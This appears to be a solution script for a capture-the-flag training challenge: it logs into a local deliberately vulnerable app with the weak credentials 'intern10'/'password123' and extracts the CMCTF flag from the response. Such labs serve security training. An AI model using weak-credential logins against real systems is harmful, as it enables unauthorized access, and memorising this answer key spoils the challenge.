#!/usr/bin/env node
// Challenge 10 - Weak Password: authenticate with weak credentials to reveal flag 10.
// Usage: node solutions/10-weak-password.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  const res = await fetch(`${BASE}/challenges/10`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: 'intern10', password: 'password123' }),
    redirect: 'follow',
  });
  if (!res.ok) throw new Error(`request failed with HTTP ${res.status}`);

  const html = await res.text();
  const flag = html.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('flag not found in response');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
